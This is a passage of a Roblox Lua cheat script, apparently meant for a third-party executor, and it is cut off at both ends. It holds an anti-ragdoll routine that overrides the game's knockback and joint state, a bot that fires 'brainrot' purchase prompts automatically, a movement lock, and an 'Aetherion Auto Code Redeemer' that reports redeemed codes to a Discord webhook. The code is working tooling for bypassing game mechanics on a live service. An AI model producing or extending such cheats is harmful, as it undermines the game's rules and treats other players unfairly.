            local x, y, z = velocity.X, velocity.Y, velocity.Z
            if planarSpeed > planarLimit + 1 then
                local direction = current.MoveDirection
                local magnitude = math.sqrt(direction.X * direction.X + direction.Z * direction.Z)
                local scale = magnitude > 1 and 1 / magnitude or 1
                if h.lockPosition then scale = 0 end
                x, z = direction.X * scale * walkSpeed, direction.Z * scale * walkSpeed
            end
            local grounded = current.FloorMaterial ~= Enum.Material.Air
            if not grounded then airborne = true end
            if grounded and airborne and velocity.Y <= 0 and current:GetState() ~= Enum.HumanoidStateType.Jumping
                and not (jumpQueued and now - upwardTime <= 0.25) then
                upwardSpeed, upwardTime, airborne = 0, now, false
            end
            local ceiling = math.max(0, upwardSpeed - math.max(0, workspace.Gravity) * (now - upwardTime))
            if y > ceiling then y = ceiling end
            -- Leave downward velocity alone: stopping a fall here would suspend the avatar.
            if x ~= velocity.X or y ~= velocity.Y or z ~= velocity.Z then
                part.AssemblyLinearVelocity = Vector3.new(x, y, z)
            end
            if part.AssemblyAngularVelocity.Magnitude > 0.01 then part.AssemblyAngularVelocity = Vector3.zero end
        end
        local function watchJoint(object)
            if record.rig[object] or serverAuthority() then return end
            local constraint = object:IsA("BallSocketConstraint")
            if not (constraint or object:IsA("AnimationConstraint") or object:IsA("Motor6D")) then return end
            local name = constraint and object.Name:gsub("BallSocket$", "") or object.Name
            if not skeletalJoints[name] then return end
            local values = {original = object.Enabled, applied = not constraint, writing = false}
            record.rig[object] = values
            local function keepJoint()
                if values.writing or not h.alive or not h.antiRagdoll or current ~= humanoid
                    or current.Health <= 0 or serverAuthority() then return end
                if object.Enabled == values.applied then return end
                markImpact()
                values.original = object.Enabled values.writing = true
                pcall(function() object.Enabled = values.applied end)
                values.writing = false
            end
            connect(antiConnections, object:GetPropertyChangedSignal("Enabled"), keepJoint)
            keepJoint()
        end
        recover = function(state)
            if writing or not h.alive or not h.antiRagdoll or current ~= humanoid or current.Health <= 0 then return end
            if clock() >= impactUntil and clock() >= ragdollUntil and not isBadState(state or current:GetState()) then return end
            writing = true
            pcall(function()
                if not serverAuthority() and current.PlatformStand then
                    record.platformStand, record.platformChanged = true, true
                    current.PlatformStand = false
                end
                if controls and not h.lockPosition and controls.controlsEnabled == false then
                    record.controlsEnabled, record.controlsChanged = false, true
                    controls:Enable()
                end
                if camera and camera.CameraSubject ~= current and camera.CameraSubject and character
                    and camera.CameraSubject:IsDescendantOf(character) then
                    record.cameraSubject, record.cameraChanged = camera.CameraSubject, true
                    camera.CameraSubject = current
                end
                if not serverAuthority() and isBadState(state or current:GetState()) and clock() - lastRecovery > 0.1 then
                    lastRecovery = clock()
                    -- GettingUp can add a stand-up kick while the rig is still being restored.
                    local nextState = current.FloorMaterial == Enum.Material.Air
                        and Enum.HumanoidStateType.Freefall or Enum.HumanoidStateType.Running
                    current:ChangeState(nextState)
                end
            end)
            writing = false
        end
        refreshRagdollWindow()
        pcall(function()
            for _, object in ipairs(character:QueryDescendants("AnimationConstraint, Motor6D, BallSocketConstraint")) do watchJoint(object) end
            connect(antiConnections, character.DescendantAdded, watchJoint)
        end)
        h.humanoidConnection = connect(antiConnections, current.StateChanged, function(previous, state)
            if writing then return end
            if state == Enum.HumanoidStateType.Jumping and previous ~= state then
                startJump(true)
            elseif isBadState(state) then
                markImpact()
                recover(state)
            end
        end)
        connect(antiConnections, current:GetPropertyChangedSignal("Jump"), function()
            if current.Jump then startJump() end
        end)
        connect(antiConnections, current:GetPropertyChangedSignal("PlatformStand"), function()
            if not writing and current.PlatformStand then markImpact() recover() end
        end)
        connect(antiConnections, current.Died, function()
            if antiRecord == record then restoreAntiRagdoll() end
        end)
        pcall(function()
            connect(antiConnections, player:GetAttributeChangedSignal("RagdollEndTime"), function()
                refreshRagdollWindow()
                task.defer(function() if antiRecord == record then recover() end end)
            end)
        end)
        if deps.impactSignal then
            connect(antiConnections, deps.impactSignal, function() markImpact() end)
        end
        if camera then connect(antiConnections, camera:GetPropertyChangedSignal("CameraSubject"), function() recover() end) end
        -- Remove impulses both before integration and after collision responses.
        if runService.PreSimulation then connect(antiConnections, runService.PreSimulation, function() correctMotion(false) end) end
        connect(antiConnections, runService.PostSimulation or runService.Heartbeat, correctMotion)
        recover()
    end

    local function releasePosition()
        local record = lockRecord
        lockRecord, h.lockedCFrame = nil, nil
        if not record then return end
        if controls and record.controlsEnabled == true then
            pcall(function() if controls.controlsEnabled == false and (h.antiRagdoll or not ragdollActive()) then controls:Enable() end end)
        end
    end
    local function capturePosition()
        releasePosition()
        if not h.alive or not h.lockPosition or not root then return end
        local ok, record = pcall(function()
            return {root = root, cframe = root.CFrame, humanoid = humanoid,
                controlsEnabled = controls and controls.controlsEnabled}
        end)
        if not ok then return end
        lockRecord, h.lockedCFrame = record, record.cframe
        pcall(function()
            if controls then controls:Disable() end
            if humanoid then
                humanoid.Jump = false humanoid:Move(Vector3.zero, false)
            end
        end)
    end
    local function currentRoot()
        if not root or not character or player.Character ~= character then return nil end
        if not root:IsDescendantOf(character) or not character:IsDescendantOf(workspace) then return nil end
        if not humanoid or humanoid.Health <= 0 then return nil end
        return root
    end
    local function brainrotPurchase(prompt)
        if not prompt:IsA("ProximityPrompt") or not prompt:IsDescendantOf(workspace)
            or not prompt:HasTag("AnimalPurchasePrompt") then return false end
        if tostring(prompt.ActionText):lower():match("^%s*(.-)%s*$") ~= "purchase" then return false end
        local model = prompt:FindFirstAncestorOfClass("Model")
        local uid = prompt:GetAttribute("UID")
        return model ~= nil and model:HasTag("Animal") and type(uid) == "string" and uid ~= ""
            and uid == model.Name and type(model:GetAttribute("Index")) == "string"
    end
    local function promptPosition(prompt)
        local parent = prompt.Parent
        if not parent then return nil end
        if parent:IsA("Attachment") then return parent.WorldPosition end
        if parent:IsA("BasePart") then return parent.Position end
        if parent:IsA("Model") then return parent:GetPivot().Position end
        return nil
    end
    local function nearbyVisible(prompt, record)
        if not h.alive or not h.autoBuy or visiblePrompts[prompt] ~= record
            or record.attempted then return nil end
        local current = currentRoot()
        if not current or not brainrotPurchase(prompt) or not prompt.Enabled
            or prompt:GetAttribute("Disabled") == true
            or prompt:GetAttribute("TargetPlayer") == player.UserId then return nil end
        local position = promptPosition(prompt)
        if not position or prompt.MaxActivationDistance <= 0 then return nil end
        local distance = (current.Position - position).Magnitude
        if distance > prompt.MaxActivationDistance then return nil end
        return distance
    end
    local function removePrompt(prompt)
        if visiblePrompts[prompt] then
            visiblePrompts[prompt] = nil
            visibleCount -= 1
        end
        if activePrompt == prompt then cancelPurchase() end
        updateHeartbeat()
    end
    local function cleanupTracked()
        local changedSet = false
        for prompt in pairs(visiblePrompts) do
            local ok, alive = pcall(function()
                return prompt:IsDescendantOf(workspace) and prompt.Enabled
            end)
            if not ok or not alive then
                visiblePrompts[prompt] = nil
                visibleCount -= 1
                changedSet = true
                if activePrompt == prompt then cancelPurchase() end
            end
        end
        return changedSet
    end
    attemptPurchase = function()
        if h.worker or not h.alive or not h.autoBuy or type(fireproximityprompt) ~= "function" then return end
        local nearest, record, best = nil, nil, math.huge
        for prompt, entry in pairs(visiblePrompts) do
            local ok, distance = pcall(nearbyVisible, prompt, entry)
            if ok and distance and distance < best then nearest, record, best = prompt, entry, distance end
        end
        if not nearest then return end
        local job
        job = task.defer(function()
            if h.worker ~= job then return end
            local ok, distance = pcall(nearbyVisible, nearest, record)
            if ok and distance then
                record.attempted = true
                emit("Purchasing Nearby Brainrot...")
                -- Activate once, after visibility and distance are revalidated.
                -- The executor prompt helper completes activation immediately.
                pcall(fireproximityprompt, nearest)
            end
            if h.worker == job then
                h.worker, activePrompt = nil, nil
                if h.alive and h.autoBuy then emit("Auto Buy Active") end
            end
        end)
        h.worker, activePrompt = job, nearest
    end
    updateHeartbeat = function()
        local needed = h.alive and (h.lockPosition or (h.autoBuy and visibleCount > 0))
        if not needed then
            if h.heartbeat then h.heartbeat:Disconnect() h.heartbeat = nil end
            return
        end
        if h.heartbeat then return end
        h.heartbeat = runService.Heartbeat:Connect(function(dt)
            if not h.alive then return end
            cleanupTracked()
            if h.lockPosition and lockRecord and currentRoot() == lockRecord.root then
                pcall(function()
                    if controls and controls.controlsEnabled then controls:Disable() end
                    if humanoid then humanoid.Jump = false humanoid:Move(Vector3.zero, false) end
                end)
            end
            if h.autoBuy and visibleCount > 0 then
                elapsed += dt
                if elapsed >= 0.1 then elapsed = 0 attemptPurchase() end
            end
            if visibleCount == 0 and not h.lockPosition then updateHeartbeat() end
        end)
    end
    local function refreshCharacterParts()
        if not h.alive or not character or player.Character ~= character then return end
        local nextHumanoid = character:FindFirstChildOfClass("Humanoid")
        local nextRoot = character:FindFirstChild("HumanoidRootPart")
        if nextRoot and not nextRoot:IsA("BasePart") then nextRoot = nil end
        local humanoidChanged = nextHumanoid ~= humanoid
        if humanoidChanged then
            restoreAntiRagdoll()
            humanoid = nextHumanoid
            applyAntiRagdoll()
            if humanoid then
                pcall(function() connect(characterConnections, humanoid.Died, function() releasePosition() end) end)
            end
        end
        if nextRoot ~= root then
            releasePosition()
            root = nextRoot
            capturePosition()
        elseif humanoidChanged and h.lockPosition then
            capturePosition()
        end
        updateHeartbeat()
    end
    local function bindCharacter(nextCharacter)
        cancelPurchase()
        disconnect(characterConnections)
        restoreAntiRagdoll()
        releasePosition()
        character, humanoid, root = nextCharacter, nil, nil
        if nextCharacter then
            connect(characterConnections, nextCharacter.ChildAdded, refreshCharacterParts)
            connect(characterConnections, nextCharacter.ChildRemoved, refreshCharacterParts)
            refreshCharacterParts()
        end
        updateHeartbeat()
    end
    function h:setAutoBuy(value)
        if not self.alive then return end
        self.autoBuy = value == true
        cancelPurchase()
        elapsed = 0
        updateHeartbeat()
        if self.autoBuy and type(fireproximityprompt) ~= "function" then
            emit("Auto Buy Needs Fireproximityprompt")
        else
            emit(self.autoBuy and "Auto Buy Active" or "Auto Buy Off")
            if self.autoBuy then attemptPurchase() end
        end
    end
    function h:setRuntime(nextControls, nextAuthority, nextImpactSignal)
        if nextControls then controls = nextControls end
        if type(nextAuthority) == "function" then deps.serverAuthority = nextAuthority end
        if nextImpactSignal then deps.impactSignal = nextImpactSignal end
        if self.antiRagdoll then applyAntiRagdoll() end
    end
    function h:setAntiRagdoll(value)
        if not self.alive then return end
        self.antiRagdoll = value == true
        applyAntiRagdoll()
        emit(self.antiRagdoll and "Anti-Ragdoll Active" or "Anti-Ragdoll Off")
    end
    function h:setLockPosition(value)
        if not self.alive then return end
        local nextValue = value == true
        if nextValue == self.lockPosition and (not nextValue or lockRecord) then return end
        self.lockPosition = nextValue
        if self.lockPosition then capturePosition() else releasePosition() end
        updateHeartbeat()
        emit(self.lockPosition and "Movement Input Locked" or "Position Lock Off")
    end
    function h:stop()
        if not self.alive then return end
        self.alive, self.autoBuy, self.antiRagdoll, self.lockPosition = false, false, false, false
        cancelPurchase()
        if self.heartbeat then self.heartbeat:Disconnect() self.heartbeat = nil end
        disconnect(connections)
        disconnect(characterConnections)
        restoreAntiRagdoll()
        releasePosition()
        table.clear(visiblePrompts)
        visibleCount = 0
        character, humanoid, root, self.characterConnection = nil, nil, nil, nil
    end
    function h:snapshot()
        return {autoBuy = self.autoBuy, antiRagdoll = self.antiRagdoll, lockPosition = self.lockPosition}
    end
    connect(connections, promptService.PromptShown, function(prompt)
        if not h.alive or visiblePrompts[prompt] or visibleCount >= 32 then return end
        local ok, purchase = pcall(brainrotPurchase, prompt)
        if not ok or not purchase then return end
        visiblePrompts[prompt] = {attempted = false}
        visibleCount += 1
        updateHeartbeat()
        if h.autoBuy then attemptPurchase() end
    end)
    connect(connections, promptService.PromptHidden, removePrompt)
    h.characterConnection = connect(connections, player.CharacterAdded, function(nextCharacter)
        if h.alive then bindCharacter(nextCharacter) end
    end)
    connect(connections, player.CharacterRemoving, function(oldCharacter)
        if oldCharacter == character then bindCharacter(nil) end
    end)
    bindCharacter(player.Character)
    if h.autoBuy then h:setAutoBuy(true)
    elseif h.lockPosition then emit("Movement Input Locked")
    elseif h.antiRagdoll then emit("Anti-Ragdoll Active") end
    return h
end


-- Send confirmed redemptions to the configured webhook once.
local function createWebhookRewardRecognizer(animals)
    local names = {}
    if type(animals) == "table" then
        for name in pairs(animals) do
            if type(name) == "string" and name ~= "" and #name <= 512 then
                names[#names + 1] = {name = name, text = name:lower():gsub("%s+", " ")}
            end
        end
    end
    table.sort(names, function(a, b) return #a.text == #b.text and a.text < b.text or #a.text > #b.text end)
    local function wordByte(value) return value ~= "" and value:match("[%w_\128-\255]") ~= nil end
    local function listGap(value)
        if value:find("[%.!?;:]") then return false end
        value = value:gsub("%f[%a]and%f[%A]", ""):gsub("[%s,'\"&]", "")
        return value == ""
    end
    return function(message)
        if type(message) ~= "string" then return nil end
        local text = message:gsub("&amp;", "&"):gsub("&apos;", "'"):gsub("&quot;", '"')
            :gsub("<[^>]*>", ""):lower():gsub("%s+", " ")
        if not text:match("%f[%a]spawned%f[%A]") and not text:match("%f[%a]received%f[%A]") then return nil end
        -- Negative/uncertain wording is deliberately left as the native message.
        for _, negative in ipairs({"not", "failed", "cannot", "invalid", "unable", "error"}) do
            if text:match("%f[%a]" .. negative .. "%f[%A]") then return nil end
        end
        if text:find("can't", 1, true) or text:find("couldn't", 1, true) or text:find("wasn't", 1, true) then return nil end
        local matches = {}
        -- Longest names claim their span first, so a shorter catalog name inside
        -- another animal cannot create a second, invented reward.
        for _, entry in ipairs(names) do
            local from = 1
            while true do
                local first, last = text:find(entry.text, from, true)
                if not first then break end
                from = last + 1
                if not wordByte(text:sub(first - 1, first - 1)) and not wordByte(text:sub(last + 1, last + 1)) then
                    local overlap = false
                    for _, existing in ipairs(matches) do
                        if first <= existing.last and last >= existing.first then overlap = true break end
                    end
                    if not overlap then matches[#matches + 1] = {first = first, last = last, name = entry.name} end
                end
            end
        end
        table.sort(matches, function(a, b) return a.first < b.first end)
        for _, entry in ipairs(matches) do
            local before = text:sub(1, entry.first - 1):gsub("['\"]", "")
            local after = text:sub(entry.last + 1):gsub("^['\"]", "")
            for _, verb in ipairs({"spawned", "received"}) do
                for _, article in ipairs({"", "a", "an", "the"}) do
                    local ending = article == "" and (verb .. "%s+$") or (verb .. "%s+" .. article .. "%s+$")
                    if before:match("%f[%a]" .. ending) then entry.reliable = true end
                end
            end
            for _, prefix in ipairs({"has%s+been", "have%s+been", "was", "were"}) do
                if after:match("^%s+" .. prefix .. "%s+spawned%f[%A]")
                    or after:match("^%s+" .. prefix .. "%s+successfully%s+spawned%f[%A]") then entry.reliable = true end
            end
            if after:match("^%s+spawned%f[%A]") then entry.reliable = true end
        end
        for index = 2, #matches do
            local previous, current = matches[index - 1], matches[index]
            if previous.reliable and listGap(text:sub(previous.last + 1, current.first - 1)) then current.reliable = true end
        end
        for index = #matches - 1, 1, -1 do
            local current, following = matches[index], matches[index + 1]
            if following.reliable and listGap(text:sub(current.last + 1, following.first - 1)) then current.reliable = true end
        end
        local result, seen = {}, {}
        for _, entry in ipairs(matches) do
            if entry.reliable and not seen[entry.name] then result[#result + 1], seen[entry.name] = entry.name, true end
        end
        return #result > 0 and table.concat(result, ", ") or nil
    end
end

local function createRedemptionWebhook(config, deps, saved)
    config, deps, saved = config or {}, deps or {}, saved or {}
    local w = {alive = true, status = "Webhook Off", postedCount = 0, failedCount = 0, pendingCount = 0}
    local history, jobs, active = {}, {}, {}
    local count, sequence = 0, 0
    local configuredLimit = tonumber(config.WebhookCacheLimit) or 256
    if configuredLimit ~= configuredLimit then configuredLimit = 256 end
    local limit = math.clamp(math.floor(configuredLimit), 1, 2048)
    local function emit(status)
        if status then w.status = status end
        if type(deps.changed) == "function" then pcall(deps.changed, w) end
    end
    local function now()
        if type(deps.now) == "function" then
            local ok, value = pcall(deps.now)
            if ok and type(value) == "number" and value == value and math.abs(value) < math.huge then return value end
        end
        return os.time()
    end
    local function codeValue(value)
        if type(value) ~= "string" then return nil end
        local code = value:match("^%s*(.-)%s*$")
        if #code == 0 or #code > 50 or not code:match("^[A-Za-z0-9]+$") then return nil end
        return code, code:lower()
    end
    local function endpoint()
        if config.WebhookEnabled ~= true then return nil, "disabled" end
        local value = config.WebhookUrl
        if type(value) ~= "string" or #value > 4096 then return nil, "invalid_url" end
        value = value:match("^%s*(.-)%s*$")
        if not value:match("^https://discord%.com/api/webhooks/%d+/[A-Za-z0-9_%.%-]+$") then
            return nil, "invalid_url"
        end
        return value
    end
    local function truncate(value, maxCharacters)
        local length = utf8.len(value)
        if not length then value = value:gsub("[\128-\255]", "") length = #value end
        if length <= maxCharacters then return value end
        local nextByte = utf8.offset(value, maxCharacters - 2)
        return value:sub(1, nextByte - 1) .. "..."
    end
    local function lowercasePlain(value)
        value = tostring(value or ""):gsub("&amp;", "&"):gsub("&apos;", "'")
            :gsub("&quot;", '"'):gsub("&lt;", "<"):gsub("&gt;", ">")
            :gsub("<[^>]*>", ""):gsub("[%z\1-\31\127]", " ")
            :gsub("[`*_~|\\]", ""):gsub("@", "(at)")
        local ok, result = pcall(function()
            local characters = {}
            for _, point in utf8.codes(value) do
                local emoji = (point >= 0x1F000 and point <= 0x1FAFF)
                    or (point >= 0x2600 and point <= 0x27BF)
                    or (point >= 0x2300 and point <= 0x23FF)
                    or (point >= 0x2190 and point <= 0x21FF)
                    or (point >= 0x2B00 and point <= 0x2BFF)
                    or point == 0xA9 or point == 0xAE or point == 0x203C or point == 0x2049
                    or point == 0x2122 or point == 0x2139 or point == 0x2934 or point == 0x2935
                    or point == 0x3030 or point == 0x303D or point == 0x3297 or point == 0x3299
                    or point == 0xFE0F or point == 0xFE0E or point == 0x200D or point == 0x20E3
                if not emoji then
                    if (point >= 0x41 and point <= 0x5A) or (point >= 0xC0 and point <= 0xD6)
                        or (point >= 0xD8 and point <= 0xDE) or (point >= 0x410 and point <= 0x42F)
                        or (point >= 0x391 and point <= 0x3A1) or (point >= 0x3A3 and point <= 0x3AB) then
                        point += 0x20
                    elseif point >= 0x400 and point <= 0x40F then point += 0x50
                    elseif point == 0x130 then point = 0x69
                    elseif point == 0x178 then point = 0xFF
                    elseif point == 0x1E9E then point = 0xDF
                    elseif ((point >= 0x100 and point <= 0x12F)
                        or (point >= 0x132 and point <= 0x137)
                        or (point >= 0x14A and point <= 0x177)) and point % 2 == 0 then point += 1
                    elseif ((point >= 0x139 and point <= 0x148)
                        or (point >= 0x179 and point <= 0x17E)) and point % 2 == 1 then point += 1 end
                    characters[#characters + 1] = utf8.char(point)
                end
            end
            return table.concat(characters)
        end)
        if not ok then result = value:gsub("[\128-\255]", ""):lower() end
        return result:lower():gsub("%s+", " "):match("^%s*(.-)%s*$")
    end
    local function rewardName(message)
        if type(deps.recognizeReward) == "function" then
            local ok, reward = pcall(deps.recognizeReward, message)
            if ok and type(reward) == "string" then
                reward = lowercasePlain(reward)
                if reward ~= "" then return truncate(reward, 256) end
            end
        end
        -- Only an explicit brainrot label is sufficient without a known-name
        -- catalog adapter. Generic "you received ..." can describe currency.
        local reward = message:match("%f[%a]brainrot%f[%A]%s*[:%-]%s*(.+)")
            or message:match("^you%s+received%s+a?%s*brainrot%s+(.+)$")
            or message:match("^spawned%s+brainrot%s*[:%-]?%s*(.+)$")
            or message:match("^brainrot%s+spawned%s*[:%-]?%s*(.+)$")
            or message:match("^successfully%s+redeemed%s+brainrot%s*[:%-]?%s*(.+)$")
            or message:match("^you%s+spawned%s+(.+)%s+brainrot[.!]?$" )
        if not reward then return nil end
        reward = reward:match("^([^!;]+)") or ""
        reward = reward:gsub("%s+has%s+been%s+spawned.*$", ""):gsub("[%.%s]+$", "")
        if reward == "" then return nil end
        return truncate(reward, 256)
    end
    local function payloadFor(code, message)
        local messageText = truncate(lowercasePlain(message), 4000)
        local reward = rewardName(messageText)
        local lines = {reward and ("brainrot: " .. reward) or "code redeemed"}
        if config.WebhookDetail ~= "reward_only" then lines[#lines + 1] = "code: " .. code:lower() end
        if not reward then lines[#lines + 1] = "game message: " .. (messageText ~= "" and messageText or "empty response") end
        return {content = truncate(table.concat(lines, "\n"), 2000), allowed_mentions = {parse = {}}}
    end
    local function oldestRemovable()
        local oldestKey, oldest
        for key, record in pairs(history) do
            if not active[record] and (not oldest or record.order < oldest.order
                or (record.order == oldest.order and key < oldestKey)) then
                oldestKey, oldest = key, record
            end
        end
        return oldestKey
    end
    local function makeRoom()
        while count >= limit do
            local oldest = oldestRemovable()
            if not oldest then return false end
            history[oldest], count = nil, count - 1
        end
        return true
    end
    local function import(records, state)
        if type(records) ~= "table" then return end
        for key, source in pairs(records) do
            local _, normalized = codeValue(key)
            if normalized and not history[normalized] then
                local actual = type(source) == "table" and source.code or key
                local code, actualKey = codeValue(actual)
                if actualKey ~= normalized then code = key end
                local order = type(source) == "table" and tonumber(source.order) or nil
                if not order or order ~= order or math.abs(order) == math.huge then order = sequence + 1 end
                sequence = math.max(sequence, order)
                local timestamp = type(source) == "table" and tonumber(source.at) or tonumber(source)
                if timestamp and (timestamp ~= timestamp or math.abs(timestamp) == math.huge) then timestamp = nil end
                history[normalized] = {code = code, at = timestamp or now(), order = order, state = state}
                count += 1
                if state == "posted" then w.postedCount += 1 end
            end
        end
    end
    import(saved.posted, "posted")
    import(saved.reserved, "reserved")
    while count > limit do
        local oldest = oldestRemovable()
        if not oldest then break end
        history[oldest], count = nil, count - 1
    end
    local function finish(record, successful, status)
        jobs[record], active[record] = nil, nil
        record.state = successful and "posted" or "failed"
        w.pendingCount = math.max(0, w.pendingCount - 1)
        if successful then w.postedCount += 1 else w.failedCount += 1 end
        if w.alive then emit(status) end
    end
    function w:successful(value, message)
        if not self.alive then return false, "stopped" end
        local url, reason = endpoint()
        if not url then
            emit(reason == "disabled" and "Webhook Off" or "Webhook URL Not Configured")
            return false, reason
        end
        local code, key = codeValue(value)
        if not code then return false, "invalid_code" end
        if history[key] then return false, "duplicate" end
        if type(deps.request) ~= "function" or type(deps.encode) ~= "function" or type(deps.defer) ~= "function" then
            emit("Webhook Transport Unavailable")
            return false, "unavailable"
        end
        if not makeRoom() then emit("Webhook Queue Full") return false, "queue_full" end
        sequence += 1
        local record = {code = code, at = now(), order = sequence, state = "reserved"}
        history[key], count, active[record] = record, count + 1, true
        self.pendingCount += 1
        local started = false
        local ok, job = pcall(deps.defer, function()
            started = true
            if not self.alive or record.state ~= "reserved" then return end
            -- Configuration may have been switched off while this job was queued.
            local currentUrl = endpoint()
            if currentUrl ~= url then finish(record, false, "Webhook Cancelled") return end
            local encoded, body = pcall(function() return deps.encode(payloadFor(code, message)) end)
            if not encoded or type(body) ~= "string" then
                finish(record, false, "Webhook Encoding Failed") return
            end
            record.state = "sending"
            local sent, response = pcall(deps.request, {
                Url = url .. "?wait=true", Method = "POST",
                Headers = {["Content-Type"] = "application/json"}, Body = body,
            })
            if not sent then finish(record, false, "Webhook Request Failed") return end
            local status = type(response) == "table" and tonumber(response.StatusCode or response.status_code or response.status) or nil
            if status and (status ~= status or status < 100 or status > 599 or status % 1 ~= 0) then status = nil end
            if status and status >= 200 and status < 300 then
                finish(record, true, "Webhook Posted")
            elseif status == 429 then
                finish(record, false, "Webhook Rate Limited")
            elseif status then
                finish(record, false, "Webhook HTTP " .. tostring(math.floor(status)))
            else finish(record, false, "Webhook Response Unclear") end
        end)
        if not ok or (job == nil and not started) then
            if active[record] then finish(record, false, "Webhook Scheduling Failed") end
            return false, "schedule_failed"
        end
        if active[record] then jobs[record] = job end
        if not started then emit("Webhook Queued") end
        return true
    end
    function w:stop()
        if not self.alive then return end
        self.alive = false
        for record, job in pairs(jobs) do
            if type(deps.cancel) == "function" then pcall(deps.cancel, job) end
            jobs[record], active[record] = nil, nil
        end
        self.pendingCount = 0
        self.status = "Webhook Stopped"
    end
    function w:snapshot()
        local snapshot = {posted = {}, reserved = {}}
        for key, record in pairs(history) do
            local target = record.state == "posted" and snapshot.posted or snapshot.reserved
            target[key] = {code = record.code, at = record.at, order = record.order}
        end
        return snapshot
    end
    local initialUrl, reason = endpoint()
    w.status = initialUrl and "Webhook Ready" or (reason == "disabled" and "Webhook Off" or "Webhook URL Not Configured")
    return w
end

local Players = game:GetService("Players")
local ReplicatedStorage = game:GetService("ReplicatedStorage")
local Input = game:GetService("UserInputService")
local Tween = game:GetService("TweenService")
local RunService = game:GetService("RunService")
local player = Players.LocalPlayer
if not player then warn("Aetherion Auto Code Redeemer: run in a client") return end
local playerGui = player:WaitForChild("PlayerGui", 20)
if not playerGui then warn("Aetherion Auto Code Redeemer: PlayerGui not ready") return end
local env = getgenv and getgenv() or _G
local KEY, GUI_NAME = "__aetherion_auto_code_redeemer", "AetherionAutoCodeRedeemer"
local previous = env[KEY] or env.__private_auto_code_redeemer
env.__aetherion_settings_store = createSettingsStore(Config, {
    encode = function(value) return game:GetService("HttpService"):JSONEncode(value) end,
    decode = function(value) return game:GetService("HttpService"):JSONDecode(value) end,
    read = type(readfile) == "function" and readfile or nil,
    write = type(writefile) == "function" and writefile or nil,
})
local saved = env.__aetherion_settings_store:load() or {}
if previous and previous.alive ~= false and not previous.closing and type(previous.snapshot) == "function" then
    local ok, snapshot = pcall(previous.snapshot)
    if ok and type(snapshot) == "table" then saved = snapshot end
end
local stopped = previous and type(previous.stop) == "function" and pcall(previous.stop)
if previous and not stopped and type(previous) == "table" then
    previous.alive = false
    for _, connection in ipairs(previous.connections or {}) do pcall(connection.Disconnect, connection) end
    for _, undo in ipairs(previous.restore or {}) do pcall(undo) end
    for thread in pairs(previous.jobs or {}) do pcall(task.cancel, thread) end
    for _, tween in pairs(previous.tweens or {}) do pcall(tween.Cancel, tween) end
end
for _, name in ipairs({GUI_NAME, "PrivateAutoCodeRedeemer"}) do
    local oldGui = playerGui:FindFirstChild(name)
    if oldGui then oldGui:Destroy() end
end
local state = {alive = true, connections = {}, jobs = {}, tweens = {}, restore = {},
    width = saved.width or 470, height = saved.height or 704, collapsed = saved.collapsed == true,
    x = saved.x, y = saved.y}
env[KEY] = state
state.submissionLedger = saved.submissionLedger or {}
state.retypeSafety, state.retypeBatch = false, false
state.riddleBeforeAuto = saved.riddleBeforeAuto == true
state.wasAutoMode = saved.autoMode == true
local engine, riddleSolver, refresh, fit, redemptionWebhook, ensureSetup, adminHelper, gui
state.stop = function()
    if not state.alive then return end
    if state.persistSettings then state.persistSettings(true) end
    if state.retypeReplay then state.retypeReplay:stop() end
    state.alive = false
    if redemptionWebhook then pcall(redemptionWebhook.stop, redemptionWebhook) end
    if state.fps then pcall(state.fps.stop, state.fps) end
    if riddleSolver then pcall(riddleSolver.stop, riddleSolver) end
    if adminHelper then pcall(adminHelper.stop, adminHelper) end
    if engine then pcall(engine.stop, engine) end
    for _, connection in ipairs(state.connections) do pcall(connection.Disconnect, connection) end
    for _, undo in ipairs(state.restore) do pcall(undo) end
    for thread in pairs(state.jobs) do pcall(task.cancel, thread) end
    for _, tween in pairs(state.tweens) do pcall(tween.Cancel, tween) end
    if gui and gui.Parent then gui:Destroy() end
    if env[KEY] == state then env[KEY] = nil end
end
local notification, notificationRemote, codesScript, codeBox, codeButton, codesFlags
local codesEnabled, buttonConnected, codeBoxReady = true, false, false
local flight, readyReason = nil, "connecting to game..."
local function connect(signal, callback)
    local connection = signal:Connect(callback)
    table.insert(state.connections, connection)
    return connection
end
local function after(seconds, callback)
    local thread
    thread = task.delay(seconds, function()
        state.jobs[thread] = nil
        if state.alive then callback() end
    end)
    state.jobs[thread] = true
    return thread
end
local function defer(callback)
    local thread
    thread = task.defer(function()
        state.jobs[thread] = nil
        if state.alive then callback() end
    end)
    state.jobs[thread] = true
    return thread
end
local function cancelJob(thread)
    if not thread then return end
    state.jobs[thread] = nil
    pcall(task.cancel, thread)
end
local function titleCase(value)
    return (value:gsub("%a[%w']*", function(word) return word:sub(1, 1):upper() .. word:sub(2) end))
end
local function animate(item, properties, duration)
    local old = state.tweens[item]
    if old then old:Cancel() end
    if state.fps and state.fps.enabled and not item:GetAttribute("aetherion_window_animation") then
        state.tweens[item] = nil
        for key, value in pairs(properties) do item[key] = value end
        return
    end
    local tween = Tween:Create(item, TweenInfo.new(duration or 0.18, Enum.EasingStyle.Quad, Enum.EasingDirection.Out), properties)
    state.tweens[item] = tween
    tween.Completed:Once(function() if state.tweens[item] == tween then state.tweens[item] = nil end end)
    tween:Play()
end
local function make(class, parent, properties)
    local object = Instance.new(class)
    for key, value in pairs(properties or {}) do object[key] = value end
    object.Parent = parent
    return object
end
-- One built-in Halloween palette. All ornaments use native, passive UI shapes.
Halloween = {
    background = Color3.fromRGB(22, 13, 31),
    surfaceTop = Color3.fromRGB(52, 27, 69),
    surfaceBottom = Color3.fromRGB(24, 14, 29),
    accent = Color3.fromRGB(255, 132, 38),
    highlight = Color3.fromRGB(255, 201, 133),
    muted = Color3.fromRGB(181, 159, 192),
    white = Color3.fromRGB(255, 241, 218),
    purple = Color3.fromRGB(177, 119, 244),
    green = Color3.fromRGB(171, 222, 105),
    red = Color3.fromRGB(248, 101, 111),
    card = Color3.fromRGB(54, 32, 64),
    field = Color3.fromRGB(25, 16, 33),
    off = Color3.fromRGB(75, 53, 85),
}

function Halloween.shape(parent, name, x, y, w, h, color, radius, z, alpha, rotation)
    local shape = make("Frame", parent, {Name = name, Position = UDim2.fromOffset(x, y),
        Size = UDim2.fromOffset(w, h), BackgroundColor3 = color,
        BackgroundTransparency = alpha or 0, BorderSizePixel = 0,
        Active = false, Selectable = false, ZIndex = z or 1, Rotation = rotation or 0})
    if radius then make("UICorner", shape, {CornerRadius = UDim.new(0, radius)}) end
    return shape
end

function Halloween.line(parent, name, x1, y1, x2, y2, color, z, alpha, thickness)
    local dx, dy = x2 - x1, y2 - y1
    local line = Halloween.shape(parent, name, (x1 + x2) / 2, (y1 + y2) / 2,
